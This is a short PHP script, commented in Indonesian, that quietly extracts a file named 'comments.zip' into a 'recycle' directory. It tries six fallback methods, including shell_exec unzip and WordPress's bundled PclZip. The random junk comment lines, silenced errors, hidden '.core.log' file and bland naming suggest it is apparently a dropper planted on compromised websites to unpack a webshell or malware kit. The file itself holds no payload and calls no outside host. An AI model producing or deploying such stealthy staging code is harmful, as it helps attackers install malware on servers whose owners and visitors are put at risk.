<?php
# c844v9T 3HXL061quBTPCI9KFob1EACkN8
# SoioKVTWtt0sbl7FSfy9

@error_reporting(0);
@ini_set('display_errors', 0);

$__f = __DIR__ . DIRECTORY_SEPARATOR . 'comments.zip';
$__d = __DIR__ . DIRECTORY_SEPARATOR . 'recycle';

function __log($s) {
    file_put_contents(__DIR__ . '/.core.log', date('H:i:s') . ' - ' . $s . "\n", FILE_APPEND);
}

function __output($code, $message) {
    __log($message);
    echo $code;
    exit;
}

// Cek apakah file zip ada
if (!file_exists($__f) || !is_readable($__f)) {
    __output(0, "Zip file not found or not readable: $__f");
}

// Pastikan direktori tujuan ada
if (!is_dir($__d)) {
    if (!@mkdir($__d, 0755, true)) {
        __output(0, "Failed to create target directory: $__d");
    }
}

// ==== MODE 1: ZipArchive ====
if (class_exists('ZipArchive')) {
    $__z = new ZipArchive();
    if ($__z->open($__f) === TRUE) {
        if ($__z->extractTo($__d)) {
            $__z->close();
            __output(1, "Mode 1: ZipArchive success");
        } else {
            __log("Mode 1: ZipArchive extraction failed");
        }
    } else {
        __log("Mode 1: ZipArchive open failed");
    }
}

// ==== MODE 2: shell_exec unzip ====
if (function_exists('shell_exec')) {
    $__c = "unzip -o " . escapeshellarg($__f) . " -d " . escapeshellarg($__d);
    $__r = shell_exec($__c);
    if ($__r !== null && strpos(strtolower($__r), 'inflating') !== false) {
        __output(1, "Mode 2: shell_exec unzip success");
    } else {
        __log("Mode 2: shell_exec unzip failed or no output");
    }
}

// ==== MODE 3: PclZip ====
if (!class_exists('PclZip')) {
    if (defined('ABSPATH') && file_exists(ABSPATH . 'wp-admin/includes/class-pclzip.php')) {
        @require_once(ABSPATH . 'wp-admin/includes/class-pclzip.php');
    }
}
if (class_exists('PclZip')) {
    $__p = new PclZip($__f);
    if ($__p->extract(PCLZIP_OPT_PATH, $__d)) {
        __output(1, "Mode 3: PclZip success");
    } else {
        __log("Mode 3: PclZip extraction failed");
    }
}

// ==== MODE 4: PharData ====
if (class_exists('PharData')) {
    try {
        $phar = new PharData($__f);
        $phar->extractTo($__d, null, true);
        __output(1, "Mode 4: PharData success");
    } catch (Exception $e) {
        __log("Mode 4: PharData failed - " . $e->getMessage());
    }
}

// ==== MODE 5: stream check zip signature ====
$zip_stream = @fopen($__f, 'rb');
if ($zip_stream) {
    $buffer = fread($zip_stream, 4);
    fclose($zip_stream);
    if ($buffer === "PK\x03\x04") {
        __log("Mode 5: Zip signature OK - file is a valid zip");
    } else {
        __output(0, "Mode 5: Invalid zip structure");
    }
} else {
    __log("Mode 5: Failed to open zip file");
}

// ==== MODE 6: /usr/bin/unzip ====
if (is_executable('/usr/bin/unzip')) {
    $__x = shell_exec("/usr/bin/unzip -o " . escapeshellarg($__f) . " -d " . escapeshellarg($__d));
    if ($__x !== null && strpos(strtolower($__x), 'inflating') !== false) {
        __output(1, "Mode 6: /usr/bin/unzip success");
    } else {
        __log("Mode 6: /usr/bin/unzip failed or no output");
    }
}

// ==== FINAL ====
__output(0, "All unzip methods failed. Manual check required.");

?>
